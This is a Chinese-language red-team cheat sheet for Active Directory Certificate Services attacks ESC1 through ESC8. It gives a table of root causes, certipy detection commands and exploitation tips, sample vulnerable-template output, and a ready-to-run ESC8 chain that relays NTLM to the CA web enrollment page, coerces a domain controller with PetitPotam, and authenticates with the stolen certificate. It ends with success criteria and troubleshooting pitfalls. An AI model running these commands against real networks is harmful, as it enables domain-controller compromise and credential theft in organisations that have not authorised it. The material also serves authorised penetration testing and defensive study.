# ESC 矩阵

| 编号 | 根因 | 判定命令 | 利用要点 |
| --- | --- | --- | --- |
| ESC1 | 模板允许申请人指定 SAN | `certipy find -vulnerable` | 申请时带 `-upn` 或 `-dns` |
| ESC2 | 模板是 `Any Purpose` | 同上 | 可用于证书伪造链 |
| ESC3 | 注册代理模板可申请 | 同上 | 代理证书 + 二次申请 |
| ESC4 | 模板 ACL 可写 | `certipy template` | 改模板为 ESC1 形态再申请 |
| ESC5 | PKI 对象 ACL（CA 对象、容器） | ACL 枚举 | 改配置或接管 CA |
| ESC6 | CA 开启 `EDITF_ATTRIBUTESUBJECTALTNAME2` | `certipy find` 标红 | 任意模板都可带 SAN |
| ESC7 | CA 管理权限 / 可批准请求 | `certipy ca` | 批准挂起请求 |
| ESC8 | NTLM 中继到 HTTP 注册 | `certipy relay` | 配合 PetitPotam/DFSCoerce |

## 枚举输出字段

```text
Template Name : VULN-TEMPLATE
Enabled       : True
Client Authentication : True
Enrollment Rights : DOMAIN\Domain Users
[+] User Enrollable
[+] Enrollee Supplies Subject
[+] Vulnerable to ESC1
```

四个条件同时成立才判 ESC1：模板启用、客户端认证、低权可注册、申请人可提供 SAN。

## ESC8 中继链

```bash
# 1. 起中继
certipy relay -target http://CA/certsrv/certfnsh.asp -ca CA -template DomainController

# 2. 触发目标机器认证（示例用 PetitPotam）
python PetitPotam.py LISTENER_IP DC_IP

# 3. 拿到机器证书
certipy auth -pfx dc.pfx -dc-ip DC
```

## 判定

- ESC1：证书 SAN = 目标账号 + `certipy auth` 取到 TGT
- ESC8：中继服务收到有效证书 + 取票成功
- ESC7：成功批准自己提交的请求并签发

## 常见坑

- 模板 `Enabled` 为 False 时，ESC4 改 ACL 后还要解禁
- 目标账号是 `Protected Users` 组时，证书认证可能被拒
- 证书过期时间 `ValidityPeriod` 过短，留够操作时间
- 吊销检查导致 `auth` 失败时，先确认 CRL/OCSP 可达性
